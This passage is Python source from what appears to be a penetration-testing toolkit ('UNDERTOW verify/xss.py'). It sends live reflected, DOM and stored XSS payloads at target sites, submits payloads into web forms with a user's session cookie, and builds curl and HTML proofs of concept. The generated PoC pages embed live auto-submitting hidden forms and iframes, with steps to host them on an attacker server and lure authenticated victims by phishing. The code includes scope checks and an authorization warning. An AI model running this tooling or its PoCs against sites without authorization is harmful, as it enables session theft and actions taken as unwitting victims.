                    (a["name"], a.get("value", ""), (a.get("type") or "text").lower()))
        elif tag == "a" and a.get("href"):
            self.links.append(a["href"])

    def handle_endtag(self, tag):
        if tag == "form":
            self._close()

    def _close(self):
        if self._cur is not None and self._cur["fields"]:
            self.forms.append(self._cur)
        self._cur = None


_STORED_PAYLOADS = (
    "<img src=x onerror=alert('{marker}')>",
    "<script>alert('{marker}')</script>",
)
_STORED_SKIP_PATH = re.compile(
    r"log-?out|sign-?out|delete|remove|destroy|unsubscribe|deactivate", re.IGNORECASE)


def _parse_headers(raw_headers: list[str] | None) -> dict[str, str]:
    out: dict[str, str] = {}
    for header in raw_headers or []:
        if ":" in header:
            name, value = header.split(":", 1)
            out[name.strip()] = value.strip()
    return out


def _safe_field_value(name: str, ftype: str, default: str) -> str:
    """Benign placeholder for the form fields that aren't carrying our
    payload -- keep hidden inputs' defaults (CSRF tokens, ids), otherwise a
    plausible value for the common field types."""
    if ftype == "hidden" and default:
        return default
    low = name.lower()
    if "mail" in low:
        return "utw-probe@example.com"
    if "phone" in low or "tel" in low:
        return "5550100"
    if "url" in low or "link" in low or "site" in low:
        return "https://example.com/"
    return "utw stored probe"


def _stored_poc_curl(action: str, data: dict[str, str], authenticated: bool) -> str:
    parts = ["curl -sk -X POST"]
    if authenticated:
        parts.append("-b '<session-cookie>'")
    for k, v in data.items():
        parts.append(f"--data-urlencode {shlex.quote(f'{k}={v}')}")
    parts.append(shlex.quote(action))
    return " ".join(parts)


def run_stored_pass(session, root: Path, hosts: set[str], args,
                    finding_index: int, browser_ok: bool) -> tuple[list[dict], int]:
    """Stored-XSS pass (opt-in: --stored). Crawls discovered pages with the
    configured session (so --cookie/--header reach auth-gated pages like a
    customer portal), finds POST forms, submits a marker-bearing payload in
    each field, then re-fetches pages looking for the payload rendered
    unescaped in an HTML response. Classic stored-XSS verification: the
    response that produces the entry and the page that renders it are two
    separate requests. SUBSIDES/creates records on the target -- that is why
    this is opt-in."""
    rows: list[dict] = []
    max_pages = args.max_stored_pages
    # Auth-gated pages (portal/account/support/...) are the stored-XSS
    # jackpot and are often alphabetically buried in a big URL pool, so
    # order the crawl seeds to visit those first instead of letting a page
    # cap cut them off.
    auth_re = re.compile(
        r"login|sign-?in|portal|account|profile|dashboard|admin|support|user|register|ticket",
        re.IGNORECASE)
    seeds = _hash_pages(root, hosts, 10_000)
    seeds.sort(key=lambda u: 0 if auth_re.search(urlsplit(u).path) else 1)
    queue = seeds[:max_pages]
    visited: set[str] = set()
    pages_crawled: list[str] = []
    forms: list[tuple[str, str, list[tuple[str, str, str]]]] = []
    seen_forms: set[tuple] = set()

    while queue and len(visited) < max_pages:
        page = queue.pop(0).split("#", 1)[0]
        if page in visited or not common.is_inscope_url(page, hosts):
            continue
        visited.add(page)
        try:
            resp = common.get_inscope(session, page, hosts, timeout=args.timeout)
        except (requests.exceptions.RequestException, ValueError):
            continue
        pages_crawled.append(page)
        if not is_html_content_type(resp.headers.get("Content-Type", "")):
            continue
        parser = _Forms()
        try:
            parser.feed(resp.text)
            parser.close()
        except (AssertionError, ValueError):
            continue
        for href in parser.links:
            try:
                link = urljoin(page, href).split("#", 1)[0]
            except ValueError:
                continue
            if link in visited or not common.is_inscope_url(link, hosts):
                continue
            if _STORED_SKIP_PATH.search(urlsplit(link).path):
                continue  # logout/delete-style link -- never navigate it
            queue.append(link)
        for form in parser.forms:
            if form["method"] != "POST":
                continue
            # Never auto-submit login/registration forms: they contain a
            # password field, submitting junk could lock accounts out, and a
            # stored XSS realistically lives in a content form, not a login.
            if any(ftype == "password" for _, _, ftype in form["fields"]):
                continue
            try:
                action = urljoin(page, form["action"] or page)
            except ValueError:
                continue
            if not common.is_inscope_url(action, hosts):
                continue
            if _STORED_SKIP_PATH.search(urlsplit(action).path):
                continue
            key = (action, tuple(f[0] for f in form["fields"]))
            if key in seen_forms:
                continue
            seen_forms.add(key)
            forms.append((page, action, form["fields"]))

    # Content-ish forms (support tickets, comments, feedback, guestbooks)
    # first, then contact/profile forms: the submission budget should go to
    # the forms a stored payload is actually rendered from, not whichever
    # form happened to sort first. Login forms were already skipped above.
    content_re = re.compile(
        r"support|ticket|comment|feedback|review|note|post|guestbook", re.IGNORECASE)
    contact_re = re.compile(r"contact|profile|message", re.IGNORECASE)

    def _form_rank(item):
        _page, action, fields = item
        hay = urlsplit(action).path.lower() + " " + " ".join(n.lower() for n, _, _ in fields)
        if content_re.search(hay):
            return 0
        if contact_re.search(hay):
            return 1
        return 2

    forms.sort(key=_form_rank)

    print(f"[*] stored-XSS pass: crawled {len(pages_crawled)} page(s), "
          f"found {len(forms)} POST form(s)")
    if not forms:
        return rows, finding_index

    stored_dom = None
    if browser_ok:
        stored_dom = DomBrowser(args.browser_timeout, cookie=args.cookie,
                                headers=_parse_headers(args.header))
        if not stored_dom.available:
            print(f"[*] stored-XSS browser confirmation unavailable: {stored_dom.error}")
            stored_dom = None

    # --max-stored-forms caps FORMS tested, not raw submissions -- one form
    # with many fields must not consume the whole budget before the next
    # (possibly more valuable) form is reached. Submissions get their own
    # generous internal ceiling.
    forms_tested = 0
    submissions = 0
    max_submissions = max(args.max_stored_forms * 8, 24)
    body_first = re.compile(
        r"message|comment|content|body|text|description|feedback|note|query|search",
        re.IGNORECASE)
    subject_like = re.compile(r"subject|title|name", re.IGNORECASE)
    try:
        for page_url, action, fields in forms:
            if forms_tested >= args.max_stored_forms or submissions >= max_submissions:
                break
            forms_tested += 1
            carriers = [f for f in fields
                        if f[2] not in ("submit", "button", "reset", "file", "image",
                                        "hidden", "checkbox", "radio", "password")]
            carriers.sort(key=lambda f: (
                0 if body_first.search(f[0]) else (1 if subject_like.search(f[0]) else 2),
                0 if f[2] in ("text", "textarea", "") else 1))
            for carrier_name, _, _ in carriers:
                if submissions >= max_submissions:
                    break
                confirmed_entry = None
                for template in _STORED_PAYLOADS:
                    if submissions >= max_submissions:
                        break
                    marker = common.random_marker("utwst")
                    payload = template.format(marker=marker)
                    data = {fname: (payload if fname == carrier_name
                                    else _safe_field_value(fname, ftype, default))
                            for fname, default, ftype in fields}
                    submissions += 1
                    time.sleep(args.delay)
                    try:
                        session.post(action, data=data, timeout=args.timeout,
                                     allow_redirects=False)
                    except (requests.exceptions.RequestException, ValueError) as exc:
                        print(f"    [stored] {action} param={carrier_name} -> submit error: {exc}")
                        break
                    # Where to look for the stored payload: the form's own
                    # page first (the classic list-page render), the action
                    # URL, other pages under the same path area, then a
                    # bounded sample of everything else -- re-fetching the
                    # whole crawl for every submission is far too slow.
                    prefix = urlsplit(page_url).path.split("/")[1:2]
                    same_area = [p for p in pages_crawled
                                 if p not in (page_url, action)
                                 and urlsplit(p).path.split("/")[1:2] == prefix]
                    others = [p for p in pages_crawled
                              if p not in (page_url, action) and p not in same_area]
                    check_urls = [page_url, action] + (same_area + others)[:20]
                    for check_url in check_urls[:args.max_stored_pages]:
                        time.sleep(args.delay)
                        try:
                            r = common.get_inscope(session, check_url, hosts, timeout=args.timeout)
                        except (requests.exceptions.RequestException, ValueError):
                            continue
                        if payload in r.text and is_html_content_type(
                                r.headers.get("Content-Type", "")):
                            confirmed_entry = (check_url, marker, payload, data)
                            break
                    if confirmed_entry:
                        break
                if not confirmed_entry:
                    continue
                hit_page, marker, payload, data = confirmed_entry
                print(f"    [stored] {action} param={carrier_name} -> payload rendered "
                      f"unescaped at {hit_page}")
                finding_index += 1
                host = urlsplit(hit_page).hostname or hit_page
                finding_dir = common.finding_folder(root, "xss", finding_index,
                                                    host, carrier_name)
                cand_stub = common.Candidate(url=action, param=carrier_name,
                                             method="POST", source="stored")
                row = {
                    "url": action, "param": carrier_name, "method": "POST",
                    "source": "stored", "marker": marker, "status": None,
                    "context": "stored_html", "chars": {}, "verdict": "stored_xss",
                    "mutations": [], "confirmed": True, "evidence_name": "stored",
                    "evidence_payload": payload,
                    "poc_curl": _stored_poc_curl(action, data,
                                                 bool(args.cookie or args.header)),
                    "poc_url": hit_page, "rendered_at": hit_page,
                    "browser_confirmed": False, "browser_message": None,
                    "screenshot": None, "poc_html": None,
                }
                if stored_dom is not None:
                    bres = stored_dom.try_payload(hit_page, marker)
                    png_path = finding_dir / "screenshot.png"
                    if stored_dom.capture(png_path):
                        row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                    if bres.get("fired"):
                        row["browser_confirmed"] = True
                        row["browser_message"] = bres.get("message")
                        print(f"       browser-confirmed: alert fired "
                              f"({bres.get('message')!r}), screenshot saved")
                    elif bres.get("error"):
                        print(f"       browser verification error: {bres['error']}")
                poc_path = finding_dir / "poc.html"
                poc_path.write_text(build_poc_html(cand_stub, row, hit_page),
                                    encoding="utf-8")
                row["poc_html"] = str(poc_path.relative_to(root)).replace("\\", "/")
                print(f"       PoC: {row['poc_curl']}")
                print(f"       PoC page: {row['poc_html']}")
                rows.append(row)
    finally:
        if stored_dom is not None:
            stored_dom.close()
    return rows, finding_index


# --------------------------------------------------------------- combined HTML

ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
img.shot{display:block;max-width:100%;border:1px solid var(--border);border-radius:6px;margin-top:8px}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    """One self-contained overview of every confirmed finding (screenshots
    embedded as data URIs, each with its parameter, a one-click PoC URL and a
    link to its per-finding poc.html). Sits in the same directory as the
    per-finding folders."""
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        shot = ""
        if r.get("screenshot"):
            p = root / r["screenshot"]
            try:
                data = base64.b64encode(p.read_bytes()).decode("ascii")
                shot = f'<img class="shot" src="data:image/png;base64,{data}" alt="screenshot">'
            except OSError:
                pass
        poc_url = r.get("poc_url") or ""
        actions = []
        if poc_url:
            actions.append(
                f'<a class="btn primary" href="{html.escape(poc_url, quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(
                f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        ev = html.escape(str(r.get("evidence_name") or ""))
        rendered = (f' <span class="meta">rendered at <code>{html.escape(r["rendered_at"])}'
                    f'</code></span>' if r.get("rendered_at") else "")
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">{"browser-confirmed" if r.get("browser_confirmed") else "confirmed"}</span>
      <span class="badge ev">{ev}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))}{rendered}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
    {shot}
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed XSS findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed XSS findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed XSS findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    """A standalone, professional PoC document for one confirmed finding --
    separate from the aggregate xss_verification.txt/.json, meant to be
    handed to a client/dev team as its own self-contained artifact (hence
    the inline CSS, no external assets besides the screenshot sitting next
    to it in the same folder)."""
    host = urlsplit(cand.url).hostname or cand.url
    context = row["context"]
    evidence_name = row["evidence_name"]
    browser_confirmed = row["browser_confirmed"]
    is_dom = evidence_name in ("dom_exec", "dom_hash")
    is_stored = evidence_name == "stored"

    esc_param = html.escape(cand.param)
    esc_payload = html.escape(row["evidence_payload"])
    esc_url = html.escape(cand.url)

    if is_stored:
        esc_poc_url = html.escape(poc_url, quote=True)
        poc_code = (
            "<!-- The confirmed payload is already persisted on the target by the POST\n"
            "     request recorded in the report's PoC curl. This iframe loads the page that\n"
            "     renders the stored payload unescaped, so any authenticated visitor\n"
            "     (including the viewer) triggers it in the target's own origin. -->\n"
            f'<iframe src="{esc_poc_url}" '
            'style="width:100%;height:320px;border:1px solid #ccc;border-radius:4px;"></iframe>'
        )
        steps = [
            "Host this file on an attacker-controlled web server (e.g. https://attacker.example/poc.html).",
            "The payload was persisted on the target by submitting the vulnerable form "
            "(see the report's PoC curl for the exact request).",
            "The embedded iframe loads the page that renders the stored payload unescaped.",
            "Any authenticated victim viewing that page runs the payload in the target's own "
            f"origin ({html.escape(host)}) -- a real attacker would steal session tokens, "
            "perform actions as the victim, or pivot further.",
        ]
    elif cand.method == "GET":
        # Embedded in a visible iframe, not an immediate window.location
        # redirect -- a redirect would navigate the whole tab away before a
        # reader (or the victim) ever saw this page's description/impact
        # text. The iframe demonstrates execution in place and keeps the
        # document itself readable.
        esc_poc_url = html.escape(poc_url, quote=True)
        poc_code = (
            "<!-- Host this file on an external/attacker-controlled origin.\n"
            "     The iframe below loads the confirmed reflected-XSS URL, executing\n"
            "     the payload in the target site's own origin with the viewer's session. -->\n"
            f'<iframe src="{esc_poc_url}" '
            'style="width:100%;height:320px;border:1px solid #ccc;border-radius:4px;"></iframe>'
        )
        steps = [
            "Host this file on an attacker-controlled web server (e.g. https://attacker.example/poc.html).",
            f"Get an authenticated victim on {html.escape(host)} to open the hosted link "
            "(phishing link, malicious ad, etc.), or open it yourself to verify.",
            "The embedded iframe loads the vulnerable URL with the confirmed payload.",
            "Observe the JavaScript executing in the target's own origin "
            f"({html.escape(host)}) inside the iframe -- this PoC uses alert(document.domain) "
            "as a harmless proof; a real attacker would substitute code to steal "
            "document.cookie/local storage, perform actions as the victim, or pivot further.",
        ]
    else:
        esc_action = html.escape(cand.url.split("?", 1)[0], quote=True)
        poc_code = (
            "<!-- Host this file on an external/attacker-controlled origin.\n"
            "     The hidden form auto-submits into a hidden iframe (not the main\n"
            "     document) so the victim's browser sends the confirmed payload to the\n"
            "     vulnerable endpoint as themselves, silently, while this page stays put. -->\n"
            '<iframe name="utw_poc_target" style="display:none;"></iframe>\n'
            f'<form id="poc" action="{esc_action}" method="POST" target="utw_poc_target">\n'
            f'  <input type="hidden" name="{esc_param}" value="{esc_payload}">\n'
            "</form>\n"
            "<script>document.getElementById('poc').submit();</script>"
        )
        steps = [
            "Host this file on an attacker-controlled web server (e.g. https://attacker.example/poc.html).",
            f"Get an authenticated victim on {html.escape(host)} to open the hosted link.",
            "The page silently auto-submits a hidden POST form carrying the confirmed payload "
            "into a hidden iframe.",
            "Observe the payload executing in the response the vulnerable endpoint renders back "
            "-- POST findings are not auto-confirmed in a real browser by this tool "
            "(see Environment below), so a manual check of the rendered response is recommended.",
        ]

    if browser_confirmed:
        severity = "Critical"
        impact = (
            "Confirmed via live, automated execution in a real headless-Chromium browser -- "
            f"the payload's alert() fired for real, proving arbitrary JavaScript execution in "
            f"{html.escape(host)}'s own origin, not just a server-side reflection. An attacker "
            "who gets a victim to load the PoC page while authenticated can steal session "
            "cookies/tokens, perform actions as the victim (CSRF-style), deface the page, or "
            "pivot to further client-side attacks."
        )
        environment = [
            "Headless Chromium (automated verification) -- payload execution independently confirmed",
            f"Target: {html.escape(host)}",
        ]
    else:
        severity = "High"
        impact = (
            "Server-side reflection confirmed byte-for-byte intact (the assembled payload survived "
            "whatever filtering/encoding is in place, unmodified). Real-browser execution has not "
            "yet been automatically confirmed for this finding -- manual verification in a browser "
            "is recommended before treating this as a fully proven, exploitable finding, especially "
            "for a POST-based parameter. If it executes, the same impact applies as any confirmed "
            f"XSS: session/token theft, CSRF-style actions as the victim, defacement, or further "
            f"client-side pivoting against {html.escape(host)}."
        )
        environment = [
            "Manual verification recommended (current Chrome/Firefox)",
            f"Target: {html.escape(host)}",
        ]

    if is_dom:
        description = (
            f"The <code>{esc_param}</code> input ({cand.method}) at {esc_url} is consumed by "
            "page JavaScript and written into the DOM without sanitization -- the server's "
            "response never changes, so the payload executes purely client-side. The "
            f"<code>{html.escape(evidence_name)}</code> payload variant was loaded in a real "
            "headless-Chromium browser and its alert() fired, proving DOM-based execution."
        )
    elif is_stored:
        rendered_at = row.get("rendered_at") or poc_url
        description = (
            f"The <code>{esc_param}</code> field (POST {esc_url}) is persisted by the "
            "application and later rendered unescaped into an HTML page "
            f"(<code>{html.escape(str(rendered_at))}</code>) -- a stored XSS: the payload "
            "runs for every visitor who views the affected page, not just the submitter."
            + (", and its alert() was independently confirmed to fire in a real "
               "headless-Chromium browser." if browser_confirmed else ".")
        )
    else:
        description = (
            f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} reflects "
            f"attacker-controlled input into a <code>{html.escape(context)}</code> context without "
            f"sufficient sanitization. The <code>{html.escape(evidence_name)}</code> payload variant "
            "was sent and reflected byte-for-byte intact in the server's response"
            + (", and was independently confirmed to execute via headless-browser automation."
               if browser_confirmed else ".")
        )

    evidence_block = ""
    if row.get("screenshot"):
        evidence_block = (
            '<div class="evidence"><h3>Evidence</h3>'
            "<p>Screenshot captured by automated headless-browser verification:</p>"
            '<img src="screenshot.png" alt="XSS PoC screenshot"></div>'
        )

    # poc_code is placed live/unescaped, not wrapped in <pre><code> --
    # per the house PoC template, this IS the functioning exploit markup:
    # hosting this file and having a victim open it is what fires the
    # payload against the real target. Wrapping it in <pre> would make the
    # browser parse the raw, unescaped <script>/<form> as real markup
    # anyway (preformatting doesn't stop tag parsing), just confusingly --
    # so it's placed as the live body content the template always intended.
    poc_block = (
        '<p class="meta">(Live PoC markup below -- hosting this file and having a victim '
        "open it executes the exploit against the real target; view this file's source "
        "to read the code without running it.)</p>\n" + poc_code
    )

    kind = "DOM-based" if is_dom else ("Stored" if is_stored else "Reflected")
    return common.render_poc_html(
        title=f"{kind} XSS PoC - {host}",
        vuln_type=f"{kind} Cross-Site Scripting (XSS)",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity=severity, description=description, impact=impact,
        poc_block=poc_block,
        steps=steps, environment=environment, evidence_block=evidence_block,
    )


def _safe_text(s: str) -> str:
    """Escape control characters (notably the literal \\x00 the
    null_byte_split mutation embeds) before writing to the human-readable
    .txt report -- a raw embedded NUL turns the whole file into something
    every text tool treats as binary."""
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/xss.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-mutations", action="store_true")
    ap.add_argument("--no-browser", action="store_true",
                     help="skip real-browser execution confirmation + screenshots")
    ap.add_argument("--browser-timeout", type=float, default=10.0)
    ap.add_argument("--no-dom", action="store_true",
                     help="skip the DOM-XSS tier (headless-Chromium DOM-sink checks)")
    ap.add_argument("--max-hash-pages", type=int, default=100,
                     help="cap on discovered pages tried for fragment-only DOM XSS")
    ap.add_argument("--cookie", metavar="COOKIE",
                     help="session Cookie header value for authenticated checks "
                          "(e.g. 'session=...') -- used by the stored-XSS pass and "
                          "for reaching auth-gated pages")
    ap.add_argument("--header", action="append", metavar="NAME:VALUE",
                     help="extra request header for authenticated checks (repeatable, "
                          "e.g. 'Authorization: Bearer ...')")
    ap.add_argument("--stored", action="store_true",
                     help="run the stored-XSS pass: crawl discovered pages with the "
                          "configured session, submit found POST forms with marker "
                          "payloads, then re-fetch pages to find the payload rendered "
                          "unescaped (WRITES DATA on the target -- forms may create records)")
    ap.add_argument("--max-stored-pages", type=int, default=200,
                     help="cap on pages crawled by the stored-XSS pass")
    ap.add_argument("--max-stored-forms", type=int, default=12,
                     help="cap on stored-XSS form submissions per run")
    args = ap.parse_args()

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/xss.py sends live XSS probe/payload requests at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "xss", hosts)
    if not candidates:
        print("no XSS candidates found (checked Loot/vuln_candidates/xss.txt, "
              "Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    browser_ok = not args.no_browser and common.browser_available()
    if args.no_browser:
        print("[*] --no-browser: confirmed findings will get a curl PoC only, no screenshot/execution proof")
    elif not browser_ok:
        print("[*] no chromium+chromedriver found -- confirmed findings will get a curl PoC only, "
              "no screenshot/execution proof")

    dom = None
    if browser_ok and not args.no_dom:
        dom = DomBrowser(args.browser_timeout)
        if dom.available:
            print("[*] DOM-XSS tier enabled (headless Chromium, shared session)")
        else:
            print(f"[*] DOM-XSS tier unavailable: {dom.error}")
            dom = None

    session = common.build_session(args.cookie, args.header)
    if args.cookie or args.header:
        print("[*] authenticated session configured (--cookie/--header)")
    report_rows = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        time.sleep(args.delay)
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url} param={cand.param} "
              f"(source: {cand.source})")
        # Belt-and-braces: probe_candidate and run_mutations catch their own
        # request errors, but an unforeseen exception in either must cost one
        # candidate row -- not the whole run (a crash before the output files
        # are written loses every finding; that exact failure happened against
        # the Northstar testbed). Anything unexpected becomes an error row.
        try:
            probe = probe_candidate(session, cand, hosts, args.timeout)
        except Exception as exc:  # noqa: BLE001
            probe = {"error": f"{type(exc).__name__}: {exc}"}
        if probe is None:
            continue
        if "error" in probe:
            print(f"    -> request error: {probe['error']}")
            report_rows.append({
                "url": cand.url, "param": cand.param, "method": cand.method,
                "source": cand.source, "error": probe["error"],
            })
            continue

        print(f"    -> context={probe['context']}  verdict={probe['verdict']}")
        if not args.no_mutations and probe["verdict"] in ESCALATE_VERDICTS:
            try:
                probe["mutations"] = run_mutations(
                    session, cand, hosts, probe["context"], args.timeout, args.delay,
                )
            except Exception as exc:  # noqa: BLE001
                # keep the char-probe evidence; nothing confirms without
                # mutation hits, so this stays honest
                probe["mutations"] = []
                print(f"    -> mutation stage aborted ({type(exc).__name__}: {exc}) "
                      "-- keeping char-probe evidence, no confirmed status")
            hits = [m for m in probe["mutations"] if m.get("reflected_intact")]
            if hits:
                print(f"    -> {len(hits)}/{len(probe['mutations'])} mutation payload(s) "
                      f"reflected byte-for-byte intact: "
                      + ", ".join(m["name"] for m in hits))

        confirmed, evidence_payload, evidence_name = classify_confirmed(probe["mutations"])

        # DOM tier: a client-side sink (innerHTML / jQuery.html / document.write)
        # consumes the parameter with a byte-identical server response, so there
        # is no server-side reflection to key on -- drive a real browser and
        # watch for the payload's own alert(marker) to fire instead.
        dom_result = None
        if (not confirmed and dom is not None and cand.method == "GET"
                and probe.get("status", 200) < 400
                and is_html_content_type(probe.get("content_type", ""))):
            time.sleep(args.delay)
            try:
                dom_result = dom_test_param(dom, cand, hosts)
            except Exception as exc:  # noqa: BLE001
                dom_result = {"fired": False, "error": f"{type(exc).__name__}: {exc}"}
            if dom_result.get("fired"):
                confirmed = True
                evidence_name = "dom_exec"
                evidence_payload = dom_result["payload"]
                print(f"    -> DOM XSS CONFIRMED via dom_exec: "
                      f"alert({dom_result['message']!r}) fired in headless Chromium")

        row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, **probe,
            "confirmed": confirmed, "evidence_name": evidence_name,
            "evidence_payload": evidence_payload, "poc_curl": None,
            "browser_confirmed": False, "browser_message": None, "screenshot": None,
            "poc_html": None,
        }

        if confirmed:
            row["poc_curl"] = build_poc_curl(cand, evidence_payload)
            print(f"    -> CONFIRMED via {evidence_name}")
            print(f"       PoC: {row['poc_curl']}")

            dom_confirmed = bool(dom_result and dom_result.get("fired"))
            poc_url = (dom_result["url"] if dom_confirmed
                       else common.set_param(cand.url, cand.param, evidence_payload))
            row["poc_url"] = poc_url
            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "xss", finding_index, host, cand.param)

            if dom_confirmed:
                row["browser_confirmed"] = True
                row["browser_message"] = dom_result["message"]
                png_path = finding_dir / "screenshot.png"
                if dom.capture(png_path):
                    row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                print(f"       browser-confirmed: alert fired ({dom_result['message']!r}), "
                      f"screenshot saved")
            elif browser_ok and cand.method == "GET":
                time.sleep(args.delay)
                png_path = finding_dir / "screenshot.png"
                bres = browser_verify(poc_url, png_path, args.browser_timeout)
                if bres.get("available") and bres.get("screenshot_saved"):
                    row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                if bres.get("fired"):
                    row["browser_confirmed"] = True
                    row["browser_message"] = bres.get("message")
                    print(f"       browser-confirmed: alert fired ({bres.get('message')!r}), "
                          f"screenshot saved")
                elif bres.get("error"):
                    print(f"       browser verification error: {bres['error']}")
            elif confirmed and cand.method == "POST":
                print("       (POST finding -- no browser screenshot/confirmation in this version)")

            poc_html_text = build_poc_html(cand, row, poc_url)
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(poc_html_text, encoding="utf-8")
            row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {row['poc_html']}")

        report_rows.append(row)

    if dom is not None:
        hash_rows, finding_index = run_dom_hash_pass(dom, root, hosts, args, finding_index)
        report_rows.extend(hash_rows)
        dom.close()

    if args.stored:
        stored_rows, finding_index = run_stored_pass(
            session, root, hosts, args, finding_index, browser_ok)
        report_rows.extend(stored_rows)

    out_dir = root / "Loot" / "verification" / "xss"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "xss_verification.json"
    out_txt = out_dir / "xss_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/xss.py -- active XSS verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: not_reflected | reflected_encoded (safe) | "
        "reflected_encoded_nonexec_followup (unescaped but this sink can't "
        "execute it directly -- check for a second consumer) | "
        "reflected_unescaped_exec (confirmed: this context will run it) | "
        "needs_manual_review (context the automated probe can't characterise "
        "safely, or a raw reflection into a non-HTML response such as "
        "application/json -- not executed by a browser on direct navigation) | "
        "not tested further unless real reflection was found.",
        "DOM XSS findings carry evidence dom_exec (parameter reaches a client-side "
        "DOM sink) or dom_hash (fragment-only location.hash sink): the server "
        "response never reflects the payload, and confirmation is the payload's own "
        "alert() firing in a real headless-Chromium browser.",
        "Stored XSS findings carry evidence stored: a POST form was submitted with the "
        "payload and re-fetching pages showed it rendered unescaped in an HTML response.",
        "'reflected byte-for-byte intact' on a mutation payload proves the "
        "server/WAF did not transform or block it, not by itself that a "
        "browser executed it -- 'browser_confirmed' lines are the ones where "
        "a real headless Chromium actually fired the payload's alert().",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if "error" in row:
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  context: {row['context']}")
